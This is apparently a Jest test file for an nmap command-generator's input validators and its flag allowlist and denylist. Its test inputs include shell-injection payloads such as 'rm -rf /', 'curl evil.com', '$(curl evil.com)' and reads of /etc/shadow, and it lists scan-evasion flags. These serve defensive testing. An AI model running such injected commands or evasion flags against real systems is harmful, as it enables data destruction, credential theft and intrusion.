import { hasShellChars, validateTarget } from '../src/lib/validators';
import { generateCommand, ALLOWED_FLAGS, FORBIDDEN_FLAGS } from '../src/lib/generator';
import { defaultWizardAnswers } from '../src/types';

// ─── Shell injection detection ─────────────────────────────────────────────────

describe('Shell character detection', () => {
  test('detects semicolons', () => {
    expect(hasShellChars('; rm -rf')).toBe(true);
    expect(hasShellChars('192.168.1.1; rm -rf /')).toBe(true);
  });

  test('detects double ampersand', () => {
    expect(hasShellChars('192.168.1.1 && echo pwned')).toBe(true);
    expect(hasShellChars('example.com&&curl evil.com')).toBe(true);
  });

  test('detects pipe operators', () => {
    expect(hasShellChars('192.168.1.1 | cat /etc/passwd')).toBe(true);
    expect(hasShellChars('example.com|id')).toBe(true);
  });

  test('detects backtick command substitution', () => {
    expect(hasShellChars('`id`')).toBe(true);
    expect(hasShellChars('192.0.2.1`whoami`')).toBe(true);
  });

  test('detects dollar sign substitution', () => {
    expect(hasShellChars('$(id)')).toBe(true);
    expect(hasShellChars('${HOME}')).toBe(true);
    expect(hasShellChars('$USER')).toBe(true);
  });

  test('detects redirection operators', () => {
    expect(hasShellChars('192.168.1.1 > /dev/null')).toBe(true);
    expect(hasShellChars('example.com < /etc/passwd')).toBe(true);
  });

  test('detects newlines and carriage returns', () => {
    expect(hasShellChars('192.168.1.1\nid')).toBe(true);
    expect(hasShellChars('example.com\rid')).toBe(true);
  });

  test('rejects shell injection via target field', () => {
    const injections = [
      '192.168.1.1; rm -rf /',
      'example.com && curl evil.com',
      '10.0.0.1 | cat /etc/shadow',
      '`id`',
      '$(curl evil.com)',
      '192.168.1.1\nrm -rf /',
    ];

    for (const injection of injections) {
      const r = validateTarget('ip', injection);
      expect(r.valid).toBe(false);
    }
  });

  test('rejects path traversal attempts', () => {
    const traversals = [
      '../etc/passwd',
      '../../root',
      '/etc/shadow',
    ];
    for (const t of traversals) {
      expect(hasShellChars(t)).toBe(true);
    }
  });
});

// ─── Allowlist enforcement ─────────────────────────────────────────────────────

describe('Command generation allowlist', () => {
  test('generated command contains only allowed flags', () => {
    const answers = {
      ...defaultWizardAnswers,
      targetType: 'ip' as const,
      targetValue: '192.0.2.10',
      portScope: 'top100' as const,
      serviceDetection: 'basic' as const,
      speed: 'conservative' as const,
      outputFormat: 'stdout' as const,
    };

    const result = generateCommand(answers);

    // Extract all flags from the command
    const parts = result.command.split(/\s+/);
    const flags = parts.filter((p) => p.startsWith('-'));

    for (const flag of flags) {
      // Strip value from combined flags like --top-ports
      const baseFlag = flag.split('=')[0];
      expect(ALLOWED_FLAGS.has(baseFlag) || baseFlag === '-p-').toBe(true);
    }
  });

  test('forbidden flags are never generated', () => {
    const answers = {
      ...defaultWizardAnswers,
      targetType: 'ip' as const,
      targetValue: '192.0.2.10',
    };

    const result = generateCommand(answers);
    const parts = result.command.split(/\s+/);
    const flags = parts.filter((p) => p.startsWith('-'));

    for (const flag of flags) {
      expect(FORBIDDEN_FLAGS.has(flag)).toBe(false);
    }
  });

  test('command does not contain chained shell operators', () => {
    const answers = {
      ...defaultWizardAnswers,
      targetType: 'ip' as const,
      targetValue: '192.0.2.10',
    };

    const result = generateCommand(answers);
    expect(result.command).not.toMatch(/[;&|`$()]/);
    expect(result.command).not.toMatch(/&&/);
    expect(result.command).not.toMatch(/\|\|/);
  });

  test('throws on invalid target', () => {
    const answers = {
      ...defaultWizardAnswers,
      targetType: 'ip' as const,
      targetValue: '999.999.999.999',
    };

    expect(() => generateCommand(answers)).toThrow();
  });

  test('throws on target with injection attempt', () => {
    const answers = {
      ...defaultWizardAnswers,
      targetType: 'ip' as const,
      targetValue: '192.168.1.1; rm -rf /',
    };

    expect(() => generateCommand(answers)).toThrow();
  });
});

// ─── Allowlist / denylist integrity ───────────────────────────────────────────

describe('Allowlist/denylist integrity', () => {
  test('forbidden flags are not in the allowed set', () => {
    for (const flag of FORBIDDEN_FLAGS) {
      expect(ALLOWED_FLAGS.has(flag)).toBe(false);
    }
  });

  test('key evasion flags are in the forbidden set', () => {
    const mustBeForbidden = ['-f', '-D', '-S', '--spoof-mac', '--script', '-A', '-T5', '-sF'];
    for (const flag of mustBeForbidden) {
      expect(FORBIDDEN_FLAGS.has(flag)).toBe(true);
    }
  });
});
